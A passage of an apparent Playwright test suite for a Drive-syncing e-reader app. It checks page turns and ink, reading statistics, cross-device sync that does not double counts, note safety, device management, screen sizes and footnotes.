    const r = await a.evaluate(() => [__ns.R.pos.p, document.querySelectorAll('.turn-layer,.turn-snap.on').length].join()); check('a second finger during a turn puts the page back', r === p0 + ',0', r); await a.evaluate(() => __ns.R.z > 1.05 || 0); }
  const page = () => a.evaluate(() => __ns.R.pos.p), was = await page(); await d.send('Input.dispatchTouchEvent', { type: 'touchStart', touchPoints: [{ x: 760, y: 450 }] }); for (const x of [700, 620, 540]) await d.send('Input.dispatchTouchEvent', { type: 'touchMove', touchPoints: [{ x, y: 450 }] }); await d.send('Input.dispatchTouchEvent', { type: 'touchEnd', touchPoints: [] }); await a.waitForTimeout(700); check('a finger turns the page and leaves no ink', await page() === was + 1 && await ink() === 2, `${was} ${await page()} ${await ink()}`);
  await a.evaluate(() => document.querySelector('#scrub').onchange({ target: { value: 1 } })); await a.waitForTimeout(700); await pen([[640, 410], [645, 411]], 2); check('its button rubs out', await ink() === 1, String(await ink())); await back(a); await idle(a); check('the writing is saved in the PDF', D.get('one').body.includes('/Ink'));
},
async stats() {
  const a = await device('A'), b = await device('B');
  await a.click('#libStats'); await stOpen(a, 'when');
  let emptyT = await a.locator('#sheet').innerText(); check('nothing read: no Gemini line', !emptyT.includes('Gemini')); await stOpen(a, 'all'); emptyT += await a.locator('#sheet').innerText();
  check('stats with nothing read', emptyT.includes('Nothing here yet') && /Counted since \d+ \w+ 20\d\d/.test(emptyT) && emptyT.includes('Read 20 pages'));
  await a.evaluate(() => __back());

  // Core existing checks + rich data
  await a.evaluate(async () => {
    const S = __ns.S, C = __ns.Cloud, d = (n) => { const x = new Date(); x.setDate(x.getDate() - n); return `${x.getFullYear()}-${String(x.getMonth() + 1).padStart(2, '0')}-${String(x.getDate()).padStart(2, '0')}`; };
    const put = (id, o) => S.save0('books', id, { added: 1, pages: 100, size: 1, pct: 0, pos: { p: 1, o: 0 }, ...o, drive: { uri: 'drive:' + id, title: id, place: 'Google Drive', sha: 'x', saved: Date.now() } });
    await put('half', { title: 'Half book', pct: .4, opened: 5, shelf: 'Finance' });
    await put('full', { title: 'Full book', pct: 1, done: true, opened: 4, shelf: 'History' });
    await put('new', { title: 'New book', shelf: 'Science' });
    await put('art', { title: 'Art piece', pct: .25, pages: 4, web: 'https://e.com/a', site: 'e.com', opened: 3, shelf: 'Finance' });
    await put('old', { title: 'Old piece', web: 'https://e.com/b', done: true, pct: 1 });
    await put('pap1', { title: 'Attention Paper', kind: 'paper', field: 'AI', pct: .5, opened: 2 });
    for (let i = 0; i < 40; i++) { C.noteRead('half', (e) => { e.m++; e.kind = 'book'; e.shelf = 'Finance'; }); C.addPages('half', 1, d(i < 10 ? 0 : i < 30 ? 1 : 20)); }
    C.noteRead('old', (e) => { e.d = 1; e.t = 'Old piece'; e.k = 'a'; e.kind = 'article'; });
    C.noteRead('pap1', (e) => { e.m = 25; e.t = 'Attention Paper'; e.k = 'b'; e.kind = 'paper'; e.shelf = 'AI'; }); C.addPages('pap1', 25, d(20)); C.addMinute(d(2)); C.addMinute(d(21)); // from the time of the minutes: a day of reading without a number
    const p = C.pages(); p[C.device].s = d(20); localStorage.setItem('ns-pages', JSON.stringify(p));
  });
  await a.click('#libStats'); await stOpen(a, 'all'); await shot(a, '13-stats');
  const t = (await a.locator('#sheet').innerText()).replace(/\s+/g, ' ');
  check('percent read and pages left, no time', /40% read, 60% left · 60 of 100 pages left/.test(t) && !/\d (min|h)\b/.test(t), t);
  check('books and articles are counted apart', /1 book finished of 3, 1 started/.test(t) && /1 article finished of 2, 1 started/.test(t), t);
  check('pages today and in all', /10 pages today 2 days in a row/.test(t) && /291 pages in all 30 pages in 7 days/.test(t), t); check('days from before pages were counted keep the streak', await a.evaluate(async () => { const { sum, old } = __ns.Cloud.readDays(); return Object.keys(old).length === 1 && Object.keys(sum).length === 3; }));
  await a.locator('#sheet .st-body .seg button', { hasText: 'Articles' }).click(); const u = await a.locator('#sheet').innerText();
  check('only articles', u.includes('Art piece') && !u.includes('Half book'));
  await a.evaluate(() => __back());
  // Removed book & paper still counted via kind/shelf in readLog
  await a.evaluate(() => { __ns.S.removeBook('old'); __ns.S.removeBook('pap1'); });
  await a.click('#libStats'); await stOpen(a, 'all');
  check('a finished article still counts after it is removed', /1\s+article finished/.test(await a.locator('#sheet').innerText()) && (await a.locator('#sheet').innerText()).includes('Finished and removed (1)'));
  await stOpen(a, 'what'); check('one line open at a time', await a.locator('#sheet .st-body:visible').count() === 1);
  const moreT = (await a.locator('#sheet').innerText()).replace(/\s+/g, ' ');
  const noCourse = (await a.locator('#sheet [data-k=what] .st-sp').allInnerTexts()).join(' ');
  check('removed paper and its topic still count', /Papers\s+1 · 25 pages/.test(moreT) && moreT.includes('Topics you read most') && /AI\s+25 pages/.test(moreT), moreT);
  await a.evaluate(() => __back());

  // the course has its own line, the lines add up to the total, and the goal counts the same books as "finished"
  const same = await a.evaluate(async () => {
    const { computeStats } = await import('./stats.js'), { kindOf } = await import('./kinds.js'), at = +new Date(2026, 11, 20), bk = (o) => ({ pct: 1, done: true, pages: 1, ...o });
    const books = new Map([['b1', bk({ title: 'A book' })], ['p1', bk({ title: 'A scan', kind: 'document' })], ['p2', bk({ title: 'A paper', kind: 'paper' })]]), log = { b1: { m: 20, d: at }, p1: { m: 5, d: at }, p2: { m: 7, d: at }, gone: { m: 3, d: at, k: 'b', kind: 'paper', t: 'Gone paper' }, course: { m: 45, k: 'c', shelf: 'Course' } };
    const d = computeStats({ S: { books }, Cloud: { readDays: () => ({ sum: { '2026-12-20': 80 }, old: {}, since: '2026-12-20' }), pages: () => ({ x: { b: { b1: 20, p1: 5, p2: 7, gone: 3, course: 45 } } }), readLog: () => ({ x: log }) }, pctOf: (b) => b.pct * 100, kindOf }, new Date(2026, 11, 28, 12));
    return [d.read, Object.values(d.split).reduce((n, x) => n + x.m, 0) + d.course.m, d.finDates.length, ...d.counts.map((c) => c[0])].join();
  });
  check('the kinds and the course add up to the total, finished books are the books of the goal', same === '80,80,1,1,0,2,1', same);
  check('no course line without course reading', !noCourse.includes('Finance course'), noCourse);
  await a.evaluate(() => { __ns.Cloud.noteRead('course', (e) => { e.k = 'c'; e.t = 'Course'; e.shelf = 'Course'; }); __ns.Cloud.addPages('course', 45, '2026-12-01'); __ns.statsSheet(); }); await stOpen(a, 'what');
  { const box = (await a.locator('#sheet [data-k=what] .st-sp').allInnerTexts()).join(' ').replace(/\s+/g, ' '); check('the finance course has its own line with its pages', /Finance course 45 pages$/.test(box), box); }
  await a.evaluate(() => { __back(); const C = __ns.Cloud, l = C.readLog(); delete l[C.device].course; localStorage.setItem('ns-read', JSON.stringify(l)); const p = C.pages(); delete p[C.device].b.course; delete p[C.device].d['2026-12-01']; localStorage.setItem('ns-pages', JSON.stringify(p)); });

  // moveRead keeps kind & shelf & max finish date
  const movedOk = await a.evaluate(() => {
    const C = __ns.Cloud;
    C.noteRead('mvA', (e) => { e.m = 10; e.d = 200; e.t = 'Moved Book'; e.k = 'b'; e.kind = 'paper'; e.shelf = 'Physics'; });
    C.noteRead('mvB', (e) => { e.m = 5; e.d = 100; });
    C.moveRead('mvA', 'mvB');
    const r = C.readLog()[C.device]?.mvB;
    return r && r.m === 15 && r.d === 200 && r.t === 'Moved Book' && r.kind === 'paper' && r.shelf === 'Physics';
  });
  check('moveRead keeps kind, shelf, title, and newest finish date', movedOk);

  // Sync without doubling across overlapping days/hours/sess/pace + convergence
  await a.evaluate(() => {
    const C = __ns.Cloud;
    for (let i = 0; i < 70; i++) C.addHour(22);
    const t0 = 1700000000000;
    C.noteSess(t0); C.noteSess(t0 + 5 * 60e3); C.noteSess(t0 + 25 * 60e3); // 2 sittings, 3 min
    C.noteTurn('bk1', t0); C.noteTurn('bk1', t0 + 1000); C.noteTurn('bk1', t0 + 11000); // rapid 1s ignored, 10s counted (1p, 0.17m)
  });
  await sync(a); await sync(b); await sync(a);
  await b.evaluate(() => {
    // Re-syncing stale smaller copy of A's own slot must never shrink or double
    const h = JSON.parse(localStorage.getItem('ns-hours')); h[__ns.Cloud.device] = Array(24).fill(0); h[__ns.Cloud.device][22] = 10; localStorage.setItem('ns-hours', JSON.stringify(h));
  });
  await sync(b); await sync(a);
  await b.click('#libStats'); await stOpen(b, 'all');
  check('the same numbers on the other device without doubling', /10 pages\s+today/.test(await b.locator('#sheet').innerText()) && await b.evaluate(() => { const C = __ns.Cloud, p = C.pages(), o = Object.keys(p).find((k) => k !== C.device); return p[o].b.half === 40; }) && await b.evaluate(() => { const h = __ns.Cloud.hours(), aId = Object.keys(h).find((k) => k !== __ns.Cloud.device); return h[aId][22] === 70 && h[__ns.Cloud.device][22] === 10 && __ns.Cloud.sess()[aId].n === 2 && __ns.Cloud.pace()[aId].p === 1; }));
  await b.evaluate(() => __back());
  const w = log.length; for (let i = 0; i < 2; i++) { await sync(a); await sync(b); }
  check('and it settles', !log.slice(w).some((l) => /^PATCH/.test(l)));

  // Scrubbing does not raise pages per hour
  await open(a, 'Plain.txt'); await shown(a);
  const paceBefore = await a.evaluate(() => JSON.stringify(__ns.Cloud.pace()));
  await a.evaluate(async () => { for (const p of [2, 3, 1, 2, 1]) document.querySelector('#scrub').onchange({ target: { value: p } }); await new Promise((r) => setTimeout(r, 250)); });
  check('scrubbing does not raise pages per hour', await a.evaluate((b0) => JSON.stringify(__ns.Cloud.pace()) === b0, paceBefore));
  await back(a);

  // Old-version library.json & unknown newer field survive sync
  const libFile = [...D.values()].find((f) => f.name === 'library.json');
  const oldCopy = JSON.parse(libFile.body.toString());
  delete oldCopy.pages; delete oldCopy.hours; delete oldCopy.sess; delete oldCopy.pace;
  for (const m of Object.values(oldCopy.read || {})) for (const e of Object.values(m)) { delete e.kind; delete e.shelf; }
  oldCopy.futureField = { ok: 1, tag: 'v99' };
  libFile.body = Buffer.from(JSON.stringify(oldCopy)); libFile.mod = ++clock;
  await sync(a);
  const afterOld = lib();
  check('old-version library.json keeps new data and future fields survive sync', afterOld.hours && afterOld.sess && afterOld.pace && afterOld.pages && afterOld.futureField?.tag === 'v99' && Object.values(afterOld.read[await a.evaluate(() => __ns.Cloud.device)] || {}).some((e) => e.kind === 'paper' && e.shelf === 'Physics'), JSON.stringify({ h: !!afterOld.hours, f: afterOld.futureField }));

  // Unit-style check via stats.js: year change, leap day, best-week ties, DST-safe weekday average
  const mathOk = await a.evaluate(async () => {
    const M = await import('./stats.js');
    const C = { readDays: () => ({ old: {}, since: '', sum: { '2024-02-28': 10, '2024-02-29': 20, '2024-03-01': 30, '2025-12-29': 40, '2026-01-02': 20, '2026-01-12': 30, '2026-01-15': 30 } }), pages: () => ({}), sess: () => ({}), pace: () => ({}), readLog: () => ({}) };
    const r = M.computeStats({ S: { books: new Map() }, Cloud: C, pctOf: () => 0, kindOf: () => 'book', categoryOf: () => '' }, new Date(2026, 0, 20, 12));
    return r.longest === 3 && r.bestWeek.m === 60 && r.bestWeekTies === 3 && r.bestWeek.k === '2026-01-12' && r.dowCount[0] === 99 && Math.abs(r.dowAvg[0] - 70 / 99) < 1e-9;
  });
  check('leap day streak, New Year week, and best-week ties are exact', mathOk);

  // Tap year calendar square & verify line updates
  await a.click('#libStats'); await stOpen(a, 'weeks'); await a.waitForSelector('#sheet .st-cal');
  const noteBefore = await a.locator('#sheet .st-wide .st-note').first().innerText();
  await a.locator('#sheet .st-cal rect.st-c4, #sheet .st-cal rect.st-c3, #sheet .st-cal rect.st-c2, #sheet .st-cal rect.st-c1').first().click({ force: true });
  const noteAfter = await a.locator('#sheet .st-wide .st-note').first().innerText();
  check('tapping a calendar square shows day and pages', noteAfter !== noteBefore && /page/.test(noteAfter), `${noteBefore} -> ${noteAfter}`);
  await a.evaluate(() => __back());

  // 5 years (1,826 days) + 500 books timing (< 100 ms) + screenshots light/dark at 390px and 800x1340
  const perf = await device('P', { width: 390, height: 800 });
  const openMs = await perf.evaluate(async () => {
    const S = __ns.S, C = __ns.Cloud, dev = C.device, now = new Date();
    const shelves = ['Finance', 'History', 'Science', 'Fiction', 'Maths', 'Biographies', 'Philosophy'];
    const days = {}, hrs = Array(24).fill(0), rlog = {};
    for (let i = 0; i < 1826; i++) {
      const d = new Date(now.getFullYear(), now.getMonth(), now.getDate() - i, 12);
      if (i % 5 === 0) continue;
      const k = `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`;
      days[k] = 15 + ((i * 37) % 95);
    }
    for (let h = 0; h < 24; h++) hrs[h] = h >= 21 || h <= 0 ? 180 + h * 4 : h >= 18 ? 110 : h >= 7 && h < 11 ? 75 : 22;
    for (let i = 0; i < 500; i++) {
      const id = 'p5_' + i, isArt = i % 7 === 0, isPap = i % 9 === 0, fin = i % 3 === 0, pct = fin ? 1 : (i % 5 === 0 ? 0.35 : 0);
      S.books.set(id, { title: `Library Volume ${i}`, pages: 240, size: 1e6, added: Date.now() - i * 864e5, opened: i < 20 ? Date.now() - i * 1e5 : 0, pct, done: fin, pos: { p: Math.max(1, Math.round(pct * 240)), o: 0 }, shelf: shelves[i % shelves.length], kind: isArt ? 'article' : isPap ? 'paper' : 'book', ...(isArt ? { web: 'https://e.com/' + i, site: 'e.com' } : {}), ...(isPap ? { field: 'Economics' } : {}) });
      if (fin || pct > 0) rlog[id] = { m: 20 + (i % 140), ...(fin ? { d: Date.now() - (i % 11) * 28 * 864e5 } : {}), t: `Library Volume ${i}`, k: isArt ? 'a' : 'b', kind: isArt ? 'article' : isPap ? 'paper' : 'book', shelf: shelves[i % shelves.length] };
    }
    localStorage.setItem('ns-pages', JSON.stringify({ [dev]: { d: days, h: hrs, b: Object.fromEntries(Object.entries(rlog).map(([k, x]) => [k, x.m])), s: Object.keys(days).sort()[0] } }));
    localStorage.setItem('ns-sess', JSON.stringify({ [dev]: { n: 412, m: 14830 } }));
    localStorage.setItem('ns-pace', JSON.stringify({ [dev]: { p: 3200, m: 6400 } }));
    localStorage.setItem('ns-read', JSON.stringify({ [dev]: rlog }));
    // Pre-warm lazy module once (first open includes dynamic import)
    __ns.statsSheet(); await new Promise((r) => setTimeout(r, 80)); __back();
    let best = 1e9; // the quickest of five: another program on the test computer must not decide
    for (let i = 0; i < 5; i++) {
      const t0 = performance.now(); __ns.statsSheet(); await new Promise((r) => setTimeout(r, 0));
      while (document.querySelector('#sheet').hidden) await new Promise((r) => setTimeout(r, 1));
      best = Math.min(best, performance.now() - t0); __back(); await new Promise((r) => setTimeout(r, 60));
    }
    return best;
  });
  check('5 years of data and 500 books open under 100 ms', openMs < 100, `${openMs.toFixed(1)} ms`);
  await perf.evaluate(() => __ns.S.save('marks', 'cfg-goal', { t: 'cfg', book: '-', week: 1, month: 4, year: 30 }));
  const view = (p) => p.evaluate(() => { const s = document.querySelector('#sheet'), r = [...s.querySelectorAll('.st-line')].map((x) => x.getBoundingClientRect()); return { wide: s.scrollWidth <= s.clientWidth + 1, fits: s.scrollHeight <= s.clientHeight + 1, charts: s.querySelectorAll('svg.st-svg').length, lines: r.length, tall: r.every((x) => x.height >= 48 && x.height < 64) }; });
  for (const [w, hh] of [[390, 844], [800, 1340]]) {
    await perf.setViewportSize({ width: w, height: hh });
    for (const paper of ['paper', 'night']) {
      await perf.evaluate((x) => { __back(); document.documentElement.dataset.paper = x; __ns.statsSheet(); }, paper); await perf.waitForSelector('#sheet .st-line'); await perf.waitForTimeout(450);
      const v = await view(perf); if (paper === 'paper') check(`the first screen is calm and fits without scrolling at ${w} px`, v.wide && v.fits && !v.charts && v.lines === 7 && v.tall, JSON.stringify(v));
      await shot(perf, `stats-${w}-${paper}`);
    }
    await perf.evaluate(() => { __back(); document.documentElement.dataset.paper = 'paper'; __ns.statsSheet(); });
    for (const k of ['when', 'weeks', 'what', 'ai', 'all']) { await stOpen(perf, k); const t0 = await perf.locator(`#sheet [data-k=${k}] .st-line`).boundingBox(); await perf.waitForTimeout(420); check(`${k}: opens on screen, nothing sticks out at ${w} px`, (await view(perf)).wide && t0.y >= 0 && t0.y < hh, JSON.stringify(t0)); await shot(perf, `stats-${w}-${k}`); }
    await perf.locator('#sheet .st-body .seg button', { hasText: 'Articles' }).click(); check(`choosing Articles keeps the line open at ${w} px`, await perf.locator('#sheet [data-k=all] .st-body').isVisible());
  }
  await perf.click('#sheet [data-k=all] .st-line'); check('a second tap closes the line', await perf.locator('#sheet .st-body:visible').count() === 0);
},
async safety() { // each of these once lost something or never settled
  const a = await device('A'), b = await device('B'), writes = () => log.filter((l) => /^PATCH/.test(l)).length, still = async (n) => { for (let i = 0; i < 2; i++) { await sync(a); await sync(b); } const w = writes(); for (let i = 0; i < 2; i++) { await sync(a); await sync(b); } await a.waitForTimeout(300); check(n, writes() === w, `${writes() - w} writes`); };
  const at = (p, n) => p.evaluate((k) => document.querySelector('#scrub').onchange({ target: { value: k } }), n).then(() => p.waitForFunction((k) => __ns.R.pos.p === k, n)), tile = (p, t) => p.locator('#grid .open', { hasText: t }).first().click().then(() => shown(p)), gone = (p, t) => p.locator('.bk', { hasText: t }).locator('.ic').click();
  await open(a, 'Lamp.epub'); await shown(a); await back(a); await sync(a); await sync(b); await tile(a, 'Lamp'); await tile(b, 'Lamp'); await at(b, 4); await back(b); await sync(b); await sync(a); check('an open book does not overwrite a newer place', Object.values(lib().books)[0].pos.p === 4, JSON.stringify(Object.values(lib().books)[0].pos)); await still('open book on one device: no endless writing'); await back(a);
  await open(a, 'Plain.txt'); await shown(a); await back(a); await sync(a); await sync(b); await tile(b, 'Plain'); await mark(b, 3); await back(b); await b.waitForTimeout(300); check('a text file on the second device is not written to', await b.evaluate(() => [...__ns.S.books.values()].find((x) => x.title === 'Plain').drive.off) === 'text' && D.get('txt').body.toString().startsWith('# Title')); await sync(b); await sync(a); check('its note still reaches the first device', await a.evaluate(() => [...__ns.S.marks.values()].filter((m) => m.t === 'hl').length) === 1);
  await gone(a, 'Plain'); await btn(a, 'Remove from library').click(); check('warned that notes are not in the file', (await a.locator('#sheet').innerText()).includes('NOT be in the file')); await btn(a, 'Tap again').click(); await a.waitForTimeout(200); await still('removed book with notes: settles'); check('and is removed everywhere', await b.locator('#grid .bk', { hasText: 'Plain' }).count() === 0);
  await tile(b, 'Lamp'); await mark(b, 5); await gone(a, 'Lamp'); await btn(a, 'Remove from library').click(); await btn(a, 'Tap again').click(); await a.waitForTimeout(200); await sync(a); await still('removed while open elsewhere: settles'); await back(b); await idle(b); check('the note being made is kept', D.get('epub').body.includes('nightstand.json') && await b.evaluate(() => __ns.S.marks.size) > 0);
  const id = await b.evaluate(() => [...__ns.S.books.keys()][0]); await tile(b, 'Lamp'); await at(b, 3); await mark(b, 6, 3); await back(b); await idle(b); await gone(b, 'Lamp'); await btn(b, 'Earlier notes').click(); const first = b.locator('#sheet .it').last(); await first.click(); await first.click(); await b.waitForTimeout(400); check('earlier notes can be put back', await b.evaluate((x) => __ns.S.marksOf(x, 'hl').length, id) === 1); check('and the newer notes are kept as a state too', (await b.evaluate((x) => __ns.S.backups(x), id)).some((x) => x.list.filter((m) => m.t === 'hl').length === 2));
  check('zip file names survive byte for byte', await a.evaluate(async () => { const { withNotes } = await import('./epub.js'), n = new Uint8Array([0x63, 0x61, 0x66, 0x82, 0x2e, 0x74]), u = (v, k) => Array.from({ length: k }, (_, i) => (v >>> (8 * i)) & 255), L = new Uint8Array([...u(0x04034b50, 4), ...u(20, 2), ...u(0, 2), ...u(0, 2), ...u(0, 4), ...u(0, 4), ...u(1, 4), ...u(1, 4), ...u(6, 2), ...u(0, 2), ...n, 65]), C = new Uint8Array([...u(0x02014b50, 4), ...u(20, 2), ...u(20, 2), ...u(0, 2), ...u(0, 2), ...u(0, 4), ...u(0, 4), ...u(1, 4), ...u(1, 4), ...u(6, 2), ...u(0, 12), ...u(0, 4), ...n]), E = new Uint8Array([...u(0x06054b50, 4), ...u(0, 4), ...u(1, 2), ...u(1, 2), ...u(C.length, 4), ...u(L.length, 4), ...u(0, 2)]); const o = new Uint8Array(await (await withNotes(new Blob([L, C, E]), {})).arrayBuffer()); return o[26] === 6 && n.every((x, i) => o[30 + i] === x); }));
},
async devices() { // devices list, sign-out mark, removal tombstone, 15-min throttle, local-before-connect, R4/R5/R6
  const a = await device('A'), b = await device('B');
  await a.evaluate(() => { window.Native.deviceInfo = () => JSON.stringify({ name: 'Galaxy Tab A9', model: 'Samsung SM-X110', ver: '1.99' }); });
  await b.evaluate(() => { window.Native.deviceInfo = () => JSON.stringify({ name: 'POCO M2 Pro', model: 'Xiaomi POCO M2 Pro', ver: '1.99' }); });
  await sync(a); await sync(b); await sync(a);
  check('devices map has both devices in library.json', Object.keys(lib().devices || {}).length === 2 && lib().v === 1, JSON.stringify(lib().devices));
  await a.click('#sync'); const dsText = await a.locator('#sheet').innerText();
  check('Drive sheet shows This device, other device, and truthful sign-out note', dsText.includes('This device') && dsText.includes('POCO M2 Pro') && /active/.test(dsText) && /does not sign it out/.test(dsText) && /Google Account/.test(dsText), dsText.slice(0, 400));
  await a.evaluate(() => __back());
  await a.click('#libStats'); await stOpen(a, 'all'); check('Stats page shows Devices line', (await a.locator('#sheet').innerText()).includes('Devices: This device')); await a.evaluate(() => __back());
  // No needless rewriting of library.json within 15 minutes
  const w0 = log.filter((l) => /^PATCH/.test(l)).length;
  for (let i = 0; i < 3; i++) { await sync(a); await sync(b); }
  check('no needless library.json rewrites within 15 minutes', log.filter((l) => /^PATCH/.test(l)).length === w0, `${log.filter((l) => /^PATCH/.test(l)).length - w0} writes`);
  // Sign out on B marks signedOut before dropping token
  await b.click('#sync'); await btn(b, 'Disconnect').click(); await btn(b, 'Tap again').click(); await b.waitForSelector('#sheet', { state: 'hidden' });
  await sync(a); await a.click('#sync'); const afterOut = await a.locator('#sheet').innerText();
  check('signing out on B marks it signed out on A', afterOut.includes('signed out'), afterOut.slice(0, 400));
  // Removing B from A creates a tombstone; B disappears, and comes back if B reconnects and syncs
  await btn(a, 'Remove').click(); await a.waitForTimeout(200); await sync(a);
  check('removing device removes it from A list and writes tombstone', !(await a.locator('#sheet').innerText()).includes('POCO M2 Pro') && Object.keys(lib().gone || {}).some((k) => k.startsWith('devices/')));
  await a.evaluate(() => __back());
  await b.evaluate(() => { localStorage.setItem('ns-token', JSON.stringify({ t: 'x', until: Date.now() + 9e6 })); localStorage.setItem('ns-linked', '1'); });
  await b.reload(); await b.waitForFunction(() => window.__ns?.S.booted);
  await b.evaluate(() => { window.Native.deviceInfo = () => JSON.stringify({ name: 'POCO M2 Pro', model: 'Xiaomi POCO M2 Pro', ver: '1.99' }); });
  await sync(b); await sync(a); await a.click('#sync');
  check('removed device comes back when it syncs again', (await a.locator('#sheet').innerText()).includes('POCO M2 Pro'));
  await a.evaluate(() => __back());
  // Books imported locally BEFORE connecting Drive upload once connected and reach B
  const c = await device('C', undefined, false);
  await c.click('#add'); const [fc] = await Promise.all([c.waitForEvent('filechooser'), btn(c, 'This device').click()]);
  await fc.setFiles({ name: 'PreConnect.pdf', mimeType: 'application/pdf', buffer: Buffer.concat([T('one.pdf'), Buffer.from('\n%pre\n')]) });
  await shown(c); await mark(c, 5); await back(c);
  await c.evaluate(() => { localStorage.setItem('ns-token', JSON.stringify({ t: 'x', until: Date.now() + 9e6 })); localStorage.setItem('ns-linked', '1'); });
  await c.reload(); await c.waitForFunction(() => window.__ns?.S.booted);
  await c.evaluate(() => __ns.pushAll()); await idle(c); await sync(c); await sync(b);
  check('book imported before Drive was connected uploads and reaches B', [...D.values()].some((f) => f.name === 'PreConnect.pdf') && await b.evaluate(() => [...__ns.S.books.values()].some((x) => x.drive.title === 'PreConnect.pdf')));
  // R4: Same local file imported on both A and B gives ONE Drive file and ONE book
  const dupBuf = Buffer.concat([T('one.pdf'), Buffer.from('\n%samefile\n')]);
  for (const [p, nm] of [[a, 'SameCopy.pdf'], [b, 'SameCopy.pdf']]) {
    await p.click('#add'); const [ch] = await Promise.all([p.waitForEvent('filechooser'), btn(p, 'This device').click()]);
    await ch.setFiles({ name: nm, mimeType: 'application/pdf', buffer: dupBuf }); await shown(p); await back(p);
  }
  await a.evaluate(() => __ns.pushAll()); await b.evaluate(() => __ns.pushAll()); await idle(a); await idle(b);
  check('R4: same local file imported on two devices gives ONE Drive file', [...D.values()].filter((f) => f.name === 'SameCopy.pdf').length === 1);
  // R5: turn() past last page logs finish, and merge takes larger minutes per book
  await open(a, 'Plain.txt'); await shown(a);
  await a.evaluate(async () => { __ns.R.page = __ns.R.pages - 1; __ns.R.k = __ns.R.x.count - 1; await __ns.turn(1); });
  check('R5: turning past last page logs finish', await a.evaluate(() => !!__ns.Cloud.readLog()[__ns.Cloud.device]?.[__ns.R.id]?.d));
  await back(a);
  // R6: manual shelf edit is never overwritten by sortOld
  await a.evaluate(async () => { const [id, bk] = [...__ns.S.books][0]; bk.shelf = 'My Custom Shelf'; bk.auto = 1; await __ns.S.save0('books', id, bk, true); await __ns.sortOld(); });
  check('R6: sortOld never overwrites a manual shelf', await a.evaluate(() => [...__ns.S.books.values()][0].shelf === 'My Custom Shelf'));
},
async sizes() { // four exact sizes: Tab A9 (1005x600, 600x1005) and POCO M2 Pro (393x873, 873x393)
  const cases = [
    ['tab-land', { width: 1005, height: 600 }, 1.33, [0, 0, 0, 0], true],
    ['tab-port', { width: 600, height: 1005 }, 1.33, [0, 0, 0, 0], false],
    ['poco-port', { width: 393, height: 873 }, 2.75, [32, 0, 0, 0], false],
    ['poco-land', { width: 873, height: 393 }, 2.75, [0, 0, 0, 32], false],
  ];
  for (const [tag, vp, dpr, ins, wantTwo] of cases) {
    const c = await br.newContext({ viewport: vp, deviceScaleFactor: dpr, hasTouch: true, serviceWorkers: 'block' });
    await c.addInitScript(() => { localStorage.setItem('ns-token', JSON.stringify({ t: 'x', until: Date.now() + 9e6 })); localStorage.setItem('ns-linked', '1'); localStorage.setItem('ns-client', 'a.apps.googleusercontent.com'); localStorage.setItem('ns-tip', '1'); });
    await c.route(/googleapis\.com/, async (r) => { const q = r.request(); if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers: { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' } }); r.fulfill(drive(q.method(), q.url(), q.postDataBuffer(), q.headers())); });
    const p = await c.newPage(); p.on('pageerror', (e) => errs.push(tag + ': ' + e.message));
    await p.goto(HOME); await p.waitForFunction(() => window.__ns?.S.booted);
    await p.evaluate(([t, r, b, l]) => window.__insets(t, r, b, l), ins);
    await open(p, 'Lamp.epub'); await shown(p); await p.waitForTimeout(150);
    const two = await p.evaluate(() => parseFloat(getComputedStyle(document.querySelector('#flow')).getPropertyValue('--cw')) < window.innerWidth * 0.55);
    const rdOver = await p.evaluate(() => document.documentElement.scrollWidth > window.innerWidth + 1);
    const cutOk = await p.evaluate(([t, l]) => { const r = document.querySelector('#view').getBoundingClientRect(); return r.top >= t - 1 && r.left >= l - 1; }, [ins[0], ins[3]]);
    await shot(p, `size-${tag}-book`);
    check(`${tag}: ${wantTwo ? 'two pages side by side' : 'one page'}`, two === wantTwo);
    check(`${tag}: no overflow & clear of cutout in reader`, !rdOver && cutOk);
    await back(p); await p.waitForTimeout(150);
    const libOver = await p.evaluate(() => document.querySelector('#lib').scrollWidth > document.querySelector('#lib').clientWidth + 1);
    const smallTap = await p.evaluate(() => [...document.querySelectorAll('#lib button')].filter((b) => b.offsetParent).some((b) => { const r = b.getBoundingClientRect(); return r.width > 0 && r.height > 0 && (r.width < 43 || r.height < 43); }));
    const hasPhoneWord = await p.evaluate(() => /\bphone\b/i.test(document.querySelector('#lib').innerText));
    await shot(p, `size-${tag}-lib`);
    check(`${tag}: library no overflow, tap targets >= 44px, says device not phone`, !libOver && !smallTap && !hasPhoneWord, `over=${libOver} tap=${smallTap} phone=${hasPhoneWord}`);
    await c.close();
  }
},
async extras2() { // footnotes in place, synced highlight colour names, Up next queue, Cite button
  const a = await device('A'), b = await device('B');
  // In-place footnote popup: real target opens #def, missing [99] is not clickable
  put({ id: 'fn', name: 'Footnotes.txt', mimeType: 'text/plain', body: Buffer.from('# Chapter 1\n\nThis claim has a real citation [1] and a missing one [99].\n\n[1] Source: Reserve Bank Annual Report, page 42.') });
  await open(a, 'Footnotes.txt'); await shown(a);
  check('footnote [1] is clickable and [99] is not', await a.locator('#flow .fn').count() === 1 && (await a.locator('#flow .fn').innerText()) === '[1]');
  await a.locator('#flow .fn').click(); await a.waitForSelector('#def:not([hidden])');
  await a.waitForTimeout(500);
  check('tapping footnote shows target in place', (await a.locator('#def').innerText()).includes('Reserve Bank Annual Report'));
  // Highlight colour names + Cite button
  await a.evaluate(() => __back()); // close popup
  await a.waitForTimeout(200);
  await mark(a, 8, 0);
  await a.evaluate(() => window.__copied = ''); await a.evaluate(() => { const o = Native.copy; Native.copy = (t) => { window.__copied = t; o(t); }; });
  await a.evaluate(() => document.querySelector('[aria-label="Contents and notes"]').click()); await btn(a, 'Notes').click();
  await btn(a, 'Name colours').click(); await a.fill('[aria-label="Yellow name"]', 'Key idea'); await btn(a, 'Save').click();
  await a.locator('#sheet [aria-label="Only key idea"]').click();
  check('custom colour name used in filter', (await a.locator('#sheet').innerText()).includes('Only Key idea'));
  await btn(a, 'Cite').click();
  check('Cite button copies quote, title and page', await a.evaluate(() => window.__copied.includes('Footnotes') && window.__copied.includes('p. 1')));
  await btn(a, 'Export notes').click();
  check('custom colour name used in export', (await a.locator('#sheet textarea').inputValue()).includes('[Key idea]'));
  await a.evaluate(() => __back()); await back(a);
  // Up next queue
  await a.locator('.bk', { hasText: 'Footnotes' }).locator('.ic').click(); await btn(a, 'Add to Up next').click(); await a.evaluate(() => __back());
  check('Up next queue appears below Continue reading', !(await a.locator('#upnext').isHidden()) && (await a.locator('#upnext').innerText()).includes('Footnotes'));
